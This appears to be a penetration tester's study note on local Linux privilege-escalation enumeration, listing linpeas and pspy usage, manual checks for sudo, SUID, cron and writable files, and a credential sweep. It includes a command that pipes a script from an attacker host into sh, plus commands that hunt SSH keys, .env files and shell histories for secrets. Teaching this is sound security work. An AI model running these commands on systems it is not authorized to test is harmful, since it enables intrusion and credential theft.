---
tags: [privesc-linux, tool]
---
# Linux Enumeration (local)

> The systematic sweep of a Linux box once you're on it. Automated tools first for coverage, then manual checks
> for the things they miss and to *understand* what you found.
> Related: [[Linux PrivEsc MOC]] · [[File Transfers]]

## Automated: linpeas (run it, then actually read it)
```bash
# Transfer it (→ [[File Transfers]]) or pipe from your web server:
curl http://LHOST/linpeas.sh | sh
./linpeas.sh -a | tee /tmp/linpeas.txt        # -a = all checks; tee to review
```
Reading linpeas output:
- **Red/yellow highlights = 95%+ likely privesc.** Start there.
- It flags: sudo rights, SUID/SGID oddities, capabilities, writable files/services, cron, kernel/sudo/pkexec
  CVEs, creds in files, internal ports, container hints.
- Don't stop at the first red flag — skim all of it; sometimes the intended path is a subtle "interesting file."

> linpeas is a *map*, not the answer. It tells you *where* to look; you still confirm and exploit manually so
> you can explain it in the report. → [[Linux PrivEsc MOC]]

## pspy — see processes/cron without root
```bash
./pspy64            # watch commands and cron jobs execute live
```
Invaluable for spotting **root-run cron/scripts** that don't appear in your crontab. Leave it running while you
poke around. → [[Cron Jobs]]

## The manual baseline (do these regardless of what linpeas says)
```bash
# Identity & privileges
id; sudo -l; groups

# System (→ kernel/distro exploits)
uname -a; cat /etc/os-release; dpkg -l 2>/dev/null | head; rpm -qa 2>/dev/null | head

# Users & homes
cat /etc/passwd | grep -v nologin | grep -v false     # accounts with real shells
ls -la /home/* /root 2>/dev/null

# SUID / SGID / capabilities
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null

# Scheduled tasks
cat /etc/crontab; ls -la /etc/cron.*; crontab -l; ls -la /var/spool/cron 2>/dev/null

# Writable stuff root touches
find / -writable -not -path "/proc/*" 2>/dev/null | grep -vE '^/(sys|dev)'
find / -perm -o+w -type f 2>/dev/null

# Network — internal-only services = pivot/privesc
ss -tulpn; netstat -tulpn 2>/dev/null; cat /etc/hosts; arp -a

# Running processes (who runs as root?)
ps auxww | grep -i root

# Mounts (NFS, unusual fs) & fstab creds
mount; cat /etc/fstab; cat /proc/mounts
```

## Credential & secret sweep
```bash
grep -rniE 'pass(word)?|secret|token|api[_-]?key' /etc /opt /var/www /home 2>/dev/null | grep -v Binary
find / \( -name "id_rsa" -o -name "*.kdbx" -o -name ".env" -o -name "*.pem" \) 2>/dev/null
cat /home/*/.bash_history /root/.bash_history 2>/dev/null
history
cat /var/mail/* 2>/dev/null
```
→ [[Password Attacks MOC]]

## Interpreting for exploitation
Map each finding to a technique note:
- Sudo entry → [[Sudo Exploitation]] + GTFOBins
- Odd SUID/cap → [[SUID SGID and Capabilities]] + GTFOBins
- Writable script run by root / cron → [[Cron Jobs]], [[PATH and Wildcard Injection]]
- Old kernel/sudo/pkexec → [[Kernel Exploits]]
- Creds → [[Password Attacks MOC]] (and `su` to every user)

## Pitfalls  #rabbit-hole
- Running linpeas and skimming only the top — the intended vector is often a mid-output "interesting file."
- Trusting a linpeas "CVE" flag without confirming the exact version — false positives happen.
- Ignoring `pspy` and thus missing a root cron that only fires every few minutes.
